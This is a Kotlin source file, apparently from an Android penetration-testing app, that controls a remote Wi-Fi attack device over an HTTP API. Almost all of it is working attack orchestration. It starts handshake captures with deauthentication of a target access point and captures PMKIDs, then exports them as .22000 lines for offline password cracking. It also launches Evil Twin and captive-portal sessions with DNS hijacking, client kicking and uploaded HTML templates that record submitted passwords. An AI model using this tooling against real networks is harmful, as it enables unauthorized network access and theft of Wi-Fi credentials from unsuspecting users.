internal fun MainViewModel.startRemoteHandshakeCaptureImpl(
    ssid: String,
    bssid: String,
    channel: Int,
    active: Boolean,
    timeoutMs: Int,
    pmkidMode: Boolean = false,
) {
    if (_remoteHandshakeCaptureBusy.value ||
        _remoteHandshakeDownloading.value ||
        _remoteWifiScanBusy.value ||
        remoteCaptureStartJob?.isActive == true ||
        remoteHandshakePollJob?.isActive == true ||
        _remoteCaptureOperation.value.isInProgress
    ) {
        _toastMessage.value = "Another remote operation is already in progress."
        return
    }
    if (_remotePortalActiveFeature.value != null || _remotePortalBusy.value) {
        _toastMessage.value = "Stop the active Remote Portal or Evil Twin session first."
        return
    }
    val cleanBssid = bssid.trim().uppercase()
    if (!Regex("^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$").matches(cleanBssid)) {
        _toastMessage.value = "Select a target access point first."
        return
    }
    val connection = remotePortalConnection()
    if (connection == null) {
        _toastMessage.value = "Remote API is not paired. Verify the API key over USB first."
        return
    }
    val kind = if (pmkidMode) RemoteCaptureKind.PMKID else RemoteCaptureKind.HANDSHAKE
    if (!isRemoteCaptureFeatureSupported(kind, _networkApiCheck.value.features)) {
        _toastMessage.value = "Firmware does not advertise remote PMKID capture. " +
            "Pair firmware 1.1.0-beta.2 or newer."
        return
    }
    val nowMs = System.currentTimeMillis()
    val safeTimeout = timeoutMs.coerceIn(5_000, 120_000)
    val safeChannel = normalizeWifiChannel(channel, 6)
    val effectiveDeauth = if (pmkidMode) false else active

    _remoteHandshakeCaptureBusy.value = true
    _remoteHandshakeArtifact.value = null
    remoteHandshakeAutoDownloadArmed = false
    expectedRemoteHandshakeSessionId = 0L
    _remoteCaptureOperation.value = RemoteCaptureOperationState().requested(
        kind = kind,
        ssid = ssid,
        bssid = cleanBssid,
        channel = safeChannel,
        timeoutMs = safeTimeout,
        nowMs = nowMs,
    )
    _remoteHandshakeCapture.value = RemoteHandshakeCaptureStatus(
        reachable = true,
        captureActive = true,
        ssid = ssid,
        bssid = cleanBssid,
        channel = safeChannel,
        timeoutMs = safeTimeout,
        remainingMs = safeTimeout.toLong(),
        deauth = effectiveDeauth,
        pmkidMode = pmkidMode,
        message = if (pmkidMode) {
            "Requesting PMKID capture; the management AP will briefly disappear."
        } else {
            "Requesting capture; the management AP will briefly disappear."
        },
        updatedAtMs = nowMs,
    )
    remoteHandshakePollJob?.cancel()
    remoteHandshakePollJob = null
    remoteCaptureStatusRefreshJob?.cancel()
    remoteCaptureStatusRefreshJob = null
    remoteCaptureStartJob?.cancel()
    remoteCaptureStartJob = scope.launch {
        try {
            val query = buildString {
                append("bssid=").append(queryEncode(cleanBssid))
                append("&channel=").append(safeChannel)
                append("&timeout_ms=").append(safeTimeout)
                append("&deauth=").append(if (effectiveDeauth) "true" else "false")
                append("&pmkid=").append(if (pmkidMode) "true" else "false")
                append("&ssid=").append(queryEncode(ssid))
            }
            val response = remotePortalHttpRequest(
                connection,
                "POST",
                "/api/v1/remote/capture/start",
                query,
            )
            if (response?.code in 200..299) {
                val sessionId = runCatching {
                    JSONObject(response?.body.orEmpty()).optLong("session_id", 0L)
                }.getOrDefault(0L)
                expectedRemoteHandshakeSessionId = sessionId
                remoteHandshakeAutoDownloadArmed = sessionId > 0L
                val acceptedAtMs = System.currentTimeMillis()
                _remoteCaptureOperation.update {
                    it.accepted(sessionId, acceptedAtMs)
                }
                if (sessionId > 0L) {
                    _remoteHandshakeCapture.update {
                        it.copy(
                            sessionId = sessionId,
                            message = "Capture accepted. The management AP is going offline…",
                            updatedAtMs = acceptedAtMs,
                        )
                    }
                }
                appendRemotePortalLogImpl(
                    "Remote ${kind.label.lowercase()} capture started for $cleanBssid " +
                        "(${safeTimeout / 1000}s, session=$sessionId).",
                )
                _toastMessage.value = if (pmkidMode) {
                    "PMKID capture started. Reconnect to the management AP after it returns."
                } else {
                    "Capture started. Reconnect to the management AP after it returns."
                }
                remoteHandshakePollJob = scope.launch {
                    pollRemoteHandshakeCaptureImpl(connection, safeTimeout)
                }
            } else {
                remoteHandshakeAutoDownloadArmed = false
                expectedRemoteHandshakeSessionId = 0L
                val error = response?.let {
                    remotePortalError(it.body, "Remote capture failed (HTTP ${it.code}).")
                } ?: "Remote capture start timed out."
                val failureKind = when {
                    response?.code == 401 || response?.code == 403 ->
                        RemoteCaptureFailureKind.AUTH_REJECTED
                    response == null -> RemoteCaptureFailureKind.API_TIMEOUT
                    else -> RemoteCaptureFailureKind.DEVICE_UNREACHABLE
                }
                _remoteCaptureOperation.update {
                    it.failed(failureKind, error, System.currentTimeMillis())
                }
                _remoteHandshakeCapture.update {
                    it.copy(
                        reachable = response != null,
                        captureActive = false,
                        message = error,
                        updatedAtMs = System.currentTimeMillis(),
                    )
                }
                _toastMessage.value = error
            }
        } catch (cancelled: CancellationException) {
            throw cancelled
        } finally {
            _remoteHandshakeCaptureBusy.value = false
        }
    }
}

private fun remoteCaptureStatusMessage(
    parsed: RemoteHandshakeCaptureStatus,
    kind: RemoteCaptureKind,
): String = when {
    parsed.captureActive && kind == RemoteCaptureKind.PMKID -> "Capturing PMKID…"
    parsed.captureActive -> "Capturing handshake…"
    parsed.pmkidReady && parsed.pmkidAllZero -> "Not vulnerable — PMKID not leaked."
    parsed.pmkidReady -> "Vulnerable — PMKID leaked."
    kind == RemoteCaptureKind.PMKID && parsed.m1Seen ->
        "Not vulnerable — PMKID not leaked."
    parsed.handshakeReady -> "Capture ready."
    kind == RemoteCaptureKind.PMKID -> "Capture finished without an M1 response."
    else -> "Capture finished without a handshake."
}

private suspend fun MainViewModel.pollRemoteHandshakeCaptureImpl(
    connection: RemotePortalConnection,
    timeoutMs: Int,
) {
    val policy = remoteCapturePollingPolicy
    val startedAtMs = _remoteCaptureOperation.value.startedAtMs
        .takeIf { it > 0L }
        ?: System.currentTimeMillis()
    var attempt = 0
    while (currentCoroutineContext().isActive) {
        val nowMs = System.currentTimeMillis()
        if (!policy.canAttempt(nowMs, startedAtMs, timeoutMs, attempt)) break
        delay(policy.delayForAttempt(attempt))
        if (!currentCoroutineContext().isActive) return

        val pollAtMs = System.currentTimeMillis()
        _remoteCaptureOperation.update { it.pollAttemptStarting(attempt, pollAtMs) }
        val response = remotePortalHttpRequest(
            connection,
            "GET",
            "/api/v1/remote/capture/status",
            timeoutMs = policy.requestTimeoutMs,
        )
        if (response == null) {
            // The management AP is expected to disappear during capture. Do
            // not surface a generic API-unreachable error here.
            val lostAtMs = System.currentTimeMillis()
            _remoteCaptureOperation.update { it.transportLost(lostAtMs) }
            _remoteHandshakeCapture.update {
                it.copy(
                    reachable = false,
                    message = "Waiting for the management AP to return…",
                    updatedAtMs = lostAtMs,
                )
            }
            attempt++
            continue
        }
        val parsed = response.takeIf { it.code in 200..299 }
            ?.let { parseRemoteHandshakeCaptureStatus(it.body) }
        if (parsed == null) {
            // A real HTTP response means the AP returned. Do not hide an auth
            // or protocol failure behind the expected-offline waiting state.
            val failedAtMs = System.currentTimeMillis()
            val authRejected = response.code == 401 || response.code == 403
            val error = if (authRejected) {
                "The device rejected the saved API key. Connect over USB and rotate the key."
            } else if (response.code in 200..299) {
                "Remote capture status returned an invalid response."
            } else {
                remotePortalError(
                    response.body,
                    "Remote capture status failed (HTTP ${response.code}).",
                )
            }
            if (authRejected) {
                _networkApiCheck.value = NetworkApiCheckResult(
                    kind = NetworkApiCheckKind.UNAUTHORIZED,
                    detail = error,
                )
            }
            _remoteCaptureOperation.update {
                it.failed(
                    if (authRejected) {
                        RemoteCaptureFailureKind.AUTH_REJECTED
                    } else {
                        RemoteCaptureFailureKind.DEVICE_UNREACHABLE
                    },
                    error,
                    failedAtMs,
                )
            }
            _remoteHandshakeCapture.update {
                it.copy(
                    captureActive = false,
                    reachable = false,
                    message = error,
                    error = if (authRejected) "" else error,
                    updatedAtMs = failedAtMs,
                )
            }
            return
        }

        val previousStatus = _remoteHandshakeCapture.value
        val kind = _remoteCaptureOperation.value.kind ?: RemoteCaptureKind.HANDSHAKE
        val finalStatus = parsed.copy(
            ssid = parsed.ssid.ifBlank { previousStatus.ssid },
            bssid = parsed.bssid.ifBlank { previousStatus.bssid },
            station = parsed.station.ifBlank { previousStatus.station },
            message = remoteCaptureStatusMessage(parsed, kind),
        )
        _remoteHandshakeCapture.value = finalStatus

        if (parsed.captureActive) {
            val activeAtMs = System.currentTimeMillis()
            _remoteCaptureOperation.update { state ->
                state.copy(
                    phase = RemoteCaptureOperationPhase.CAPTURE_RUNNING,
                    failure = RemoteCaptureFailureKind.NONE,
                    message = "Capture running on the device; management AP is offline as expected.",
                    updatedAtMs = activeAtMs,
                )
            }
            attempt++
            continue
        }

        val reconnectedAtMs = System.currentTimeMillis()
        _remoteCaptureOperation.update { it.reconnected(reconnectedAtMs) }
        val expected = expectedRemoteHandshakeSessionId
        if (parsed.handshakeReady && expected > 0L && parsed.sessionId == expected) {
            // Fetch status/artifact immediately on reconnect. The download
            // path marks CAPTURE_RESULT_SYNCED when the local save completes.
            downloadRemoteHandshakeCaptureImpl(automatic = true)
        } else if (parsed.handshakeReady) {
            remoteHandshakeAutoDownloadArmed = false
            expectedRemoteHandshakeSessionId = 0L
            _remoteCaptureOperation.update {
                it.synced(reconnectedAtMs, finalStatus.message.ifBlank { "Capture result ready." })
            }
        } else {
            remoteHandshakeAutoDownloadArmed = false
            expectedRemoteHandshakeSessionId = 0L
            _remoteCaptureOperation.update {
                it.synced(
                    reconnectedAtMs,
                    finalStatus.message.ifBlank { "Capture finished without a saved artifact." },
                )
            }
        }
        return
    }
    if (!currentCoroutineContext().isActive) return
    val timeoutAtMs = System.currentTimeMillis()
    val message = "Capture window ended without a final status. " +
        "Reconnect to the management AP and tap Refresh."
    _remoteCaptureOperation.update {
        it.failed(RemoteCaptureFailureKind.CAPTURE_TIMEOUT, message, timeoutAtMs)
    }
    _remoteHandshakeCapture.update {
        it.copy(
            captureActive = false,
            reachable = false,
            message = message,
            updatedAtMs = timeoutAtMs,
        )
    }
}

internal fun MainViewModel.refreshRemoteHandshakeCaptureImpl() {
    if (remoteCaptureStatusRefreshJob?.isActive == true) return
    val connection = remotePortalConnection() ?: run {
        if (!_remoteCaptureOperation.value.isExpectedOffline) {
            _remoteHandshakeCapture.update {
                it.copy(
                    reachable = false,
                    message = "Remote API is not paired. Verify the API key over USB.",
                    updatedAtMs = System.currentTimeMillis(),
                )
            }
        }
        return
    }
    remoteCaptureStatusRefreshJob = scope.launch {
        try {
            val response = remotePortalHttpRequest(
                connection,
                "GET",
                "/api/v1/remote/capture/status",
                timeoutMs = 3_000,
            )
            val parsed = response?.takeIf { it.code in 200..299 }
                ?.let { parseRemoteHandshakeCaptureStatus(it.body) }
            val nowMs = System.currentTimeMillis()
            if (parsed == null) {
                if (response == null) {
                    if (_remoteCaptureOperation.value.isExpectedOffline) {
                        _remoteCaptureOperation.update { it.transportLost(nowMs) }
                        _remoteHandshakeCapture.update {
                            it.copy(
                                reachable = false,
                                message = "Waiting for the management AP to return…",
                                updatedAtMs = nowMs,
                            )
                        }
                    } else {
                        _remoteHandshakeCapture.update {
                            it.copy(
                                reachable = false,
                                message = "Reconnect to the management AP and refresh.",
                                updatedAtMs = nowMs,
                            )
                        }
                    }
                } else {
                    val authRejected = response.code == 401 || response.code == 403
                    val error = if (authRejected) {
                        "The device rejected the saved API key. Connect over USB and rotate the key."
                    } else if (response.code in 200..299) {
                        "Remote capture status returned an invalid response."
                    } else {
                        remotePortalError(
                            response.body,
                            "Remote capture status failed (HTTP ${response.code}).",
                        )
                    }
                    if (authRejected) {
                        _networkApiCheck.value = NetworkApiCheckResult(
                            kind = NetworkApiCheckKind.UNAUTHORIZED,
                            detail = error,
                        )
                    }
                    if (_remoteCaptureOperation.value.isInProgress) {
                        _remoteCaptureOperation.update {
                            it.failed(
                                if (authRejected) {
                                    RemoteCaptureFailureKind.AUTH_REJECTED
                                } else {
                                    RemoteCaptureFailureKind.DEVICE_UNREACHABLE
                                },
                                error,
                                nowMs,
                            )
                        }
                    }
                    _remoteHandshakeCapture.update {
                        it.copy(
                            reachable = false,
                            message = error,
                            updatedAtMs = nowMs,
                        )
                    }
                }
                return@launch
            }

            val kind = _remoteCaptureOperation.value.kind ?: if (parsed.pmkidMode) {
                RemoteCaptureKind.PMKID
            } else {
                RemoteCaptureKind.HANDSHAKE
            }
            val finalStatus = parsed.copy(
                message = remoteCaptureStatusMessage(parsed, kind),
            )
            _remoteHandshakeCapture.value = finalStatus
            val op = _remoteCaptureOperation.value
            if (op.isExpectedOffline || op.phase == RemoteCaptureOperationPhase.RECONNECTED) {
                _remoteCaptureOperation.update { it.reconnected(nowMs) }
            }
            val expected = expectedRemoteHandshakeSessionId
            when {
                parsed.captureActive -> {
                    if (op.isExpectedOffline) {
                        _remoteCaptureOperation.update {
                            it.copy(
                                phase = RemoteCaptureOperationPhase.CAPTURE_RUNNING,
                                message = "Capture still running on the device…",
                                updatedAtMs = nowMs,
                            )
                        }
                    }
                }
                parsed.handshakeReady && expected > 0L && parsed.sessionId == expected -> {
                    downloadRemoteHandshakeCaptureImpl(automatic = true)
                }
                parsed.handshakeReady -> {
                    remoteHandshakeAutoDownloadArmed = false
                    expectedRemoteHandshakeSessionId = 0L
                    if (op.isInProgress || op.phase == RemoteCaptureOperationPhase.RECONNECTED) {
                        _remoteCaptureOperation.update {
                            it.synced(nowMs, finalStatus.message.ifBlank { "Capture result ready." })
                        }
                    }
                }
                op.isInProgress || op.phase == RemoteCaptureOperationPhase.RECONNECTED -> {
                    remoteHandshakeAutoDownloadArmed = false
                    expectedRemoteHandshakeSessionId = 0L
                    _remoteCaptureOperation.update {
                        it.synced(
                            nowMs,
                            finalStatus.message.ifBlank { "Capture finished without a saved artifact." },
                        )
                    }
                }
            }
        } finally {
            remoteCaptureStatusRefreshJob = null
        }
    }
}

/** Cancels only local waiting/polling; the device capture may still finish. */
internal fun MainViewModel.cancelRemoteCaptureWaitImpl() {
    remoteCaptureStartJob?.cancel()
    remoteCaptureStartJob = null
    remoteHandshakePollJob?.cancel()
    remoteHandshakePollJob = null
    remoteCaptureStatusRefreshJob?.cancel()
    remoteCaptureStatusRefreshJob = null
    remoteHandshakeAutoDownloadArmed = false
    expectedRemoteHandshakeSessionId = 0L
    val nowMs = System.currentTimeMillis()
    if (_remoteCaptureOperation.value.isInProgress) {
        _remoteCaptureOperation.update { it.cancelled(nowMs) }
    }
    _remoteHandshakeCapture.update {
        it.copy(
            captureActive = false,
            message = "Stopped waiting for the management AP. Reconnect and tap Refresh to check the result.",
            updatedAtMs = nowMs,
        )
    }
}

internal fun MainViewModel.downloadRemoteHandshakeCaptureImpl(
    force: Boolean = false,
    automatic: Boolean = false,
) {
    if (_remoteHandshakeDownloading.value) return
    val status = _remoteHandshakeCapture.value
    if (!status.handshakeReady || status.sessionId == 0L) return
    if (automatic) {
        if (!remoteHandshakeAutoDownloadArmed) return
        val expected = expectedRemoteHandshakeSessionId
        if (expected == 0L || status.sessionId == 0L || status.sessionId != expected) return
    }
    val existing = _remoteHandshakeArtifact.value
    if (!force && existing != null && File(existing.localPath).isFile) {
        if (automatic) {
            remoteHandshakeAutoDownloadArmed = false
            expectedRemoteHandshakeSessionId = 0L
            _remoteCaptureOperation.update {
                it.synced(System.currentTimeMillis(), "Capture result already saved locally.")
            }
        } else {
            _toastMessage.value = "Capture PCAP is already saved. Use Download again to overwrite."
        }
        return
    }
    val connection = remotePortalConnection() ?: return
    _remoteHandshakeDownloading.value = true
    scope.launch {
        try {
            val downloadId = status.sessionId
            val downloaded = runCatching {
                downloadRemoteHandshakePcap(connection, downloadId)
            }.getOrElse { failure ->
                val message = "Could not download the remote capture PCAP: " +
                    (failure.message ?: failure.javaClass.simpleName)
                _toastMessage.value = message
                appendRemotePortalLogImpl(message)
                val failedAtMs = System.currentTimeMillis()
                _remoteCaptureOperation.update {
                    it.copy(
                        phase = RemoteCaptureOperationPhase.RECONNECTED,
                        failure = RemoteCaptureFailureKind.DOWNLOAD_FAILED,
                        message = message,
                        updatedAtMs = failedAtMs,
                    )
                }
                return@launch
            }
            val analysis = analyzeRemoteHandshakePcap(downloaded)
            val capturedAtMs = System.currentTimeMillis()
            val finalSsid = status.ssid.ifBlank { analysis?.ssid.orEmpty() }
            val finalBssid = status.bssid.ifBlank { analysis?.bssid.orEmpty() }
            val statusPmkid = if (status.pmkidReady && status.pmkidHex.length == 32) {
                CapturedPmkid(
                    pmkidHex = status.pmkidHex.lowercase(),
                    bssid = status.bssid.ifBlank { finalBssid },
                    station = status.station,
                    ssid = finalSsid,
                    source = "remote",
                )
            } else {
                null
            }
            val pcapPmkid = analysis?.pmkid
            val finalPmkid = (statusPmkid ?: pcapPmkid)?.let { candidate ->
                candidate.copy(
                    bssid = candidate.bssid.ifBlank { finalBssid },
                    station = candidate.station.ifBlank { status.station },
                    ssid = candidate.ssid.ifBlank { finalSsid },
                    source = "remote",
                )
            }?.takeIf { it.hasPmkid && it.bssid.isNotBlank() }
            val handshakeValid = analysis?.completeHandshake != null
            val isPmkidCapture = status.pmkidMode || status.pmkidReady || finalPmkid != null
            val artifactValid = handshakeValid || finalPmkid?.isValid == true
            val validationMessage = when {
                handshakeValid -> ""
                finalPmkid?.isAllZero == true ->
                    "PMKID not leaked (all-zero value)."
                finalPmkid != null -> ""
                else -> "Downloaded PCAP does not contain a complete M1/M2 handshake or PMKID."
            }
            if (!handshakeValid && finalPmkid?.isAllZero == true) {
                // Do not retain a PCAP for an all-zero / non-leaked PMKID.
                downloaded.delete()
                remotePortalHttpRequest(
                    connection,
                    "POST",
                    "/api/v1/remote/capture/delete",
                    timeoutMs = 3_000,
                )
                _remoteHandshakeArtifact.value = null
                _remoteHandshakeCapture.update {
                    it.copy(
                        captureActive = false,
                        handshakeReady = false,
                        sessionId = 0L,
                        handshakeId = "",
                        reachable = true,
                        message = "Not vulnerable — PMKID not leaked.",
                        updatedAtMs = System.currentTimeMillis(),
                    )
                }
                remoteHandshakeAutoDownloadArmed = false
                expectedRemoteHandshakeSessionId = 0L
                _remoteCaptureOperation.update {
                    it.synced(
                        System.currentTimeMillis(),
                        "Not vulnerable — PMKID not leaked. No PCAP was saved.",
                    )
                }
                _toastMessage.value = "PMKID not leaked. No PCAP was saved."
                appendRemotePortalLogImpl("Remote PMKID not leaked; no PCAP retained.")
                return@launch
            }
            val directory = File(app.filesDir, "Pcap/Handshakes").apply { mkdirs() }
            val fileName = if (isPmkidCapture) {
                targetPmkidCaptureFileName(finalSsid, finalBssid)
            } else {
                targetCaptureFileName(finalSsid, finalBssid, handshake = true)
            }
            val destination = File(directory, fileName)
            downloaded.copyTo(destination, overwrite = true)
            downloaded.delete()
            exportPcapToRootIfConfigured(destination, force = true, subdirectory = "Handshakes")
            val exportablePmkid = finalPmkid != null && !finalPmkid.isAllZero
            val pmkidLine = if (exportablePmkid) {
                finalPmkid?.let { Wpa22000Exporter.buildPmkidLine(it) }
            } else {
                null
            }
            if (exportablePmkid && finalPmkid != null && pmkidLine != null) {
                withContext(Dispatchers.IO) {
                    val pmkidDir = File(app.filesDir, "Pcap/22000").apply { mkdirs() }
                    File(
                        pmkidDir,
                        targetPmkid22000FileName(finalPmkid.ssid, finalPmkid.bssid),
                    ).writeText(pmkidLine + "\n")
                }
                exportPmkid22000ToRootIfConfigured(finalPmkid, pmkidLine)
            }
            _remoteHandshakeArtifact.value = RemoteHandshakeArtifact(
                handshakeId = status.handshakeId,
                ssid = finalSsid,
                bssid = finalBssid,
                station = if (finalPmkid != null && status.station.isBlank()) {
                    finalPmkid.station
                } else {
                    status.station
                },
                fileSize = status.fileSize.takeIf { it > 0 } ?: destination.length().toInt(),
                localPath = destination.absolutePath,
                capturedAtMs = capturedAtMs,
                valid = artifactValid,
                validationMessage = validationMessage,
                pmkid = finalPmkid,
            )
            if (handshakeValid && finalBssid.isNotBlank()) {
                upsertCapturedHandshakeImpl(
                    CapturedHandshakeEntry(
                        bssid = finalBssid,
                        ssid = finalSsid,
                        channel = status.channel.coerceIn(1, 14),
                        pcapPath = destination.absolutePath,
                        capturedAt = timestampNow(),
                    ),
                )
            }

            // The local copy is now authoritative. Remove the device-side PCAP
            // so the next status check cannot present it as an old capture.
            val deletedRemoteCopy = remotePortalHttpRequest(
                connection,
                "POST",
                "/api/v1/remote/capture/delete",
                timeoutMs = 3_000,
            )?.code in 200..299
            val pmkidNotLeaked = finalPmkid?.isAllZero == true
            val captureLabel = if (finalPmkid != null && !handshakeValid) {
                if (pmkidNotLeaked) "PMKID not leaked result" else "PMKID capture"
            } else {
                "Handshake"
            }
            val finalMessage = if (deletedRemoteCopy) {
                "$captureLabel saved and device copy cleared."
            } else {
                "$captureLabel saved, but the device copy could not be cleared."
            }
            _remoteHandshakeCapture.update {
                it.copy(
                    captureActive = false,
                    handshakeReady = false,
                    sessionId = 0L,
                    handshakeId = "",
                    reachable = true,
                    message = finalMessage,
                    updatedAtMs = System.currentTimeMillis(),
                )
            }
            remoteHandshakeAutoDownloadArmed = false
            expectedRemoteHandshakeSessionId = 0L
            _remoteCaptureOperation.update {
                it.synced(System.currentTimeMillis(), finalMessage)
            }
            _toastMessage.value = when {
                finalPmkid != null && !handshakeValid && pmkidNotLeaked ->
                    "PMKID not leaked. PCAP saved as $fileName."
                finalPmkid != null && !handshakeValid ->
                    "Vulnerable — PMKID leaked. Saved as $fileName."
                artifactValid -> "Handshake saved as $fileName."
                else -> "PCAP saved as $fileName, but it could not be validated."
            }
            appendRemotePortalLogImpl(
                when {
                    finalPmkid != null && !handshakeValid && pmkidNotLeaked ->
                        "Remote PMKID not leaked; PCAP saved as $fileName."
                    finalPmkid != null && !handshakeValid ->
                        "Remote PMKID leaked; saved as $fileName and converted to WPA*01 .22000."
                    artifactValid -> "Remote handshake saved as $fileName."
                    else -> "Remote PCAP saved as $fileName: $validationMessage"
                },
            )
            if (!deletedRemoteCopy) {
                appendRemotePortalLogImpl(
                    "Device handshake file cleanup failed; it will be replaced by the next capture.",
                )
            }
        } finally {
            _remoteHandshakeDownloading.value = false
        }
    }
}

internal fun MainViewModel.startRemotePortalImpl(
    feature: RemotePortalFeature,
    ssid: String,
    channel: Int,
    targetBssid: String,
    idleKickSeconds: Int,
    showNotice: Boolean,
    dnsHijack: Boolean,
    handshakeId: String = "",
) {
    if (_remotePortalBusy.value) return
    if (_remoteCaptureOperation.value.isInProgress ||
        _remoteHandshakeCaptureBusy.value ||
        _remoteHandshakeDownloading.value ||
        _remoteWifiScanBusy.value
    ) {
        _toastMessage.value = "Stop the active remote capture or scan before starting a portal session."
        return
    }
    val cleanSsid = ssid.trim()
    if (cleanSsid.isBlank() || cleanSsid.length > 32) {
        _toastMessage.value = "Enter a valid SSID (1-32 characters)."
        return
    }
    if (!isValidWifiChannel(channel)) {
        _toastMessage.value = "Select a valid 2.4 GHz or 5 GHz Wi-Fi channel."
        return
    }
    val cleanBssid = targetBssid.trim()
    if (feature == RemotePortalFeature.EVIL_TWIN &&
        !Regex("^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$").matches(cleanBssid)
    ) {
        _toastMessage.value = "Enter the target BSSID for Evil Twin."
        return
    }
    val connection = remotePortalConnection()
    if (connection == null) {
        _toastMessage.value = "Remote API is not paired. Verify the API key over USB first."
        return
    }
    _remotePortalBusy.value = true
    finishRemoteEvilTwinCaptureImpl()
    _remotePortalEvents.value = emptyList()
    _remotePortalSubmissions.value = emptyList()
    remotePortalLastProcessedSubmissionId = 0L
    remotePortalLastProcessedEventId = 0L
    remotePortalSessionKey = ""
    clearRemotePortalCursor()
    val portalModeName = if (feature == RemotePortalFeature.EVIL_TWIN) "evil_twin" else "portal"
    _portalMode.value = portalModeName
    _portalSsid.value = cleanSsid
    val safeChannel = normalizeWifiChannel(channel, 6)
    _portalChannel.value = safeChannel
    if (feature == RemotePortalFeature.EVIL_TWIN) {
        _evilTwinMetrics.value = PortalSessionMetrics(ssid = cleanSsid, channel = safeChannel)
        _evilTwinVisitors.value = emptyList()
        _evilTwinPasswords.value = emptyList()
        _evilTwinResults.value = emptyList()
        _evilTwinEventLog.value = emptyList()
        _portalCredentials.value = emptyList()
    } else {
        _portalMetrics.value = PortalSessionMetrics(ssid = cleanSsid, channel = safeChannel)
        _portalVisitors.value = emptyList()
        _portalCredentials.value = emptyList()
    }
    _portalHandshake.value = EapolHandshake()
    _portalWpaHandshake.value = WpaHandshake()
    val cleanHandshakeId = handshakeId.trim()
    scope.launch {
        try {
            if (feature == RemotePortalFeature.EVIL_TWIN && cleanHandshakeId.isNotBlank()) {
                val remoteArtifact = _remoteHandshakeArtifact.value?.takeIf {
                    it.handshakeId == cleanHandshakeId &&
                        it.bssid.equals(cleanBssid, ignoreCase = true) &&
                        File(it.localPath).isFile
                }
                val localEntry = autoHandshake.captures.value.firstOrNull {
                    it.bssid.equals(cleanBssid, ignoreCase = true) && File(it.pcapPath).isFile
                }
                val artifactPath = remoteArtifact?.localPath ?: localEntry?.pcapPath
                if (artifactPath.isNullOrBlank()) {
                    _toastMessage.value =
                        "The selected handshake artifact is no longer available. Capture or download it again."
                    return@launch
                }
                val artifactFile = File(artifactPath)
                if (!artifactFile.isFile) {
                    _toastMessage.value = "The attached handshake PCAP file is missing."
                    return@launch
                }
                val attachedAnalysis = analyzeRemoteHandshakePcap(artifactFile)
                val attachedComplete = attachedAnalysis?.completeHandshake
                if (attachedComplete == null) {
                    _toastMessage.value =
                        "The attached handshake PCAP could not be parsed as a complete WPA handshake."
                    appendRemotePortalLogImpl(
                        "${feature.label}: attached handshake $cleanHandshakeId could not be parsed.",
                    )
                    return@launch
                }
                _portalHandshake.value =
                    attachedAnalysis.eapolHandshake ?: EapolHandshake()
                _portalWpaHandshake.value = attachedComplete
                remoteCapturePcapFile = artifactFile
                appendRemotePortalLogImpl(
                    "${feature.label}: attached handshake $cleanHandshakeId.",
                )
            }
            val hasSelectedHtml = _remoteHtmlSelectedUri.value != null ||
                _remoteHtmlTemplateId.value != null
            if (!hasSelectedHtml) {
                _toastMessage.value = "Select an HTML template or file before starting ${feature.label}."
                return@launch
            }
            if (!waitForRemoteApiReady(connection)) {
                val message = "Remote API is unreachable. Reconnect the phone to the " +
                    "management AP, wait a moment, then try again."
                _toastMessage.value = message
                appendRemotePortalLogImpl("${feature.label}: $message")
                return@launch
            }
            if (!uploadRemoteHtmlTemplateSuspend(connection, cleanSsid)) {
                val detail = _remoteHtmlTemplateMessage.value?.takeIf { it.isNotBlank() }
                val message = detail?.let { "HTML upload failed: $it" }
                    ?: "HTML upload failed; ${feature.label} was not started."
                _toastMessage.value = message
                appendRemotePortalLogImpl("${feature.label}: $message")
                return@launch
            }
            val query = buildString {
                append("ssid=").append(queryEncode(cleanSsid))
                append("&channel=").append(safeChannel)
                append("&idle_kick_seconds=")
                    .append(idleKickSeconds.coerceIn(0, 600))
                append("&show_notice=").append(if (showNotice) "true" else "false")
                append("&dns_hijack=").append(if (dnsHijack) "true" else "false")
                append("&mode=").append(queryEncode(feature.apiMode))
                if (cleanBssid.isNotBlank()) append("&bssid=").append(queryEncode(cleanBssid))
                if (cleanHandshakeId.isNotBlank()) {
                    append("&handshake_id=").append(queryEncode(cleanHandshakeId))
                }
            }
            val response = remotePortalHttpRequest(
                connection,
                "POST",
                "/api/v1/portal/start",
                query,
            )
            if (response?.code in 200..299) {
                remotePortalSessionActive = true
                _remotePortalActiveFeature.value = feature
                _remotePortalStatus.update {
                    it.copy(
                        reachable = true,
                        running = true,
                        transitionPending = true,
                        message = "AP transition started. Reconnect the phone to '$cleanSsid', " +
                            "then tap Refresh.",
                        updatedAtMs = System.currentTimeMillis(),
                    )
                }
                val remoteSessionId = System.currentTimeMillis().toString()
                if (feature == RemotePortalFeature.EVIL_TWIN) {
                    remoteHandshakeDownloadedToken = ""
                    _evilTwinCapturePath.value = remoteCapturePcapFile?.absolutePath
                    activePortalTargetBssid = cleanBssid
                    startRemoteEvilTwinSessionTracking(
                        sessionId = remoteSessionId,
                        remoteDeviceId = _networkModeProfile.value.expectedDeviceId
                            .ifBlank { _activeNetworkDeviceId.value.orEmpty() },
                        ssid = cleanSsid,
                        bssid = cleanBssid,
                        channel = channel.coerceIn(1, 13),
                        pcapPath = remoteCapturePcapFile?.absolutePath,
                    )
                }
                synchronized(credentialLock) {
                    activeCredentialSession = CredentialSession(
                        id = remoteSessionId,
                        source = if (feature == RemotePortalFeature.EVIL_TWIN) {
                            CredentialSource.EVIL_TWIN
                        } else {
                            CredentialSource.PORTAL
                        },
                        ssid = cleanSsid,
                        bssid = cleanBssid,
                        channel = channel.coerceIn(1, 13),
                        startedAt = timestampNow(),
                        endedAt = null,
                        pcapPath = remoteCapturePcapFile?.absolutePath,
                        credentials = emptyList(),
                    )
                }
                appendLog("Remote ${feature.label} start requested: $cleanSsid", tag = "network")
                appendRemotePortalLogImpl("${feature.label}: start requested for $cleanSsid.")
                _toastMessage.value = "Remote ${feature.label} starting; reconnect to $cleanSsid."
            } else if (response != null) {
                val error = remotePortalError(response.body, "Remote start failed (HTTP ${response.code}).")
                val displayError = when (error) {
                    "template_not_ready" ->
                        "The HTML template was not ready on the firmware. Re-select it and try again."
                    else -> error
                }
                _remotePortalStatus.update {
                    it.copy(reachable = true, message = displayError, updatedAtMs = System.currentTimeMillis())
                }
                _toastMessage.value = displayError
                appendRemotePortalLogImpl("${feature.label}: start failed — $displayError")
            } else {
                _remotePortalStatus.update {
                    it.copy(
                        reachable = false,
                        message = "Could not reach the Remote API to start ${feature.label}.",
                        updatedAtMs = System.currentTimeMillis(),
                    )
                }
                _toastMessage.value = "Remote ${feature.label} start timed out."
            }
        } finally {
            _remotePortalBusy.value = false
        }
    }
}

